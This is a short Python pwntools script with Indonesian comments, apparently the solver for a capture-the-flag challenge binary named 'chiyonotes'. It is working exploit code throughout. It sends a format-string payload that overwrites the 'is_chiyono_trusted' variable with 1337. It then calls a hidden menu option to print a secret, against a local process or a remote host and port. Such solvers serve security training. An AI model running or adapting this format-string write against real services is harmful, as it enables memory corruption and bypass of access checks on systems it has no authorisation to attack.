#!/usr/bin/env python3
# Versi pendek pake pwntools. Butuh `pip install pwntools`.
from pwn import *
import os

BINARY = "../dist/chiyonotes"
OFFSET = 6  # posisi argumen buffer `feedback` di stack (udah dikalibrasi manual)

elf = context.binary = ELF(BINARY)
if len(sys.argv) == 1:
    io = process(os.path.abspath(BINARY), cwd=os.path.dirname(os.path.abspath(BINARY)))
else:
    io = remote(sys.argv[1], int(sys.argv[2]))

io.sendlineafter(b"> ", b"77")
payload = fmtstr_payload(OFFSET, {elf.sym["is_chiyono_trusted"]: 1337}, write_size="short")
io.sendlineafter(b"saranmu:", payload)

io.sendlineafter(b"> ", b"99")
io.recvuntil(b"Latihan Rahasia: ")
print(io.recvline().decode().strip())
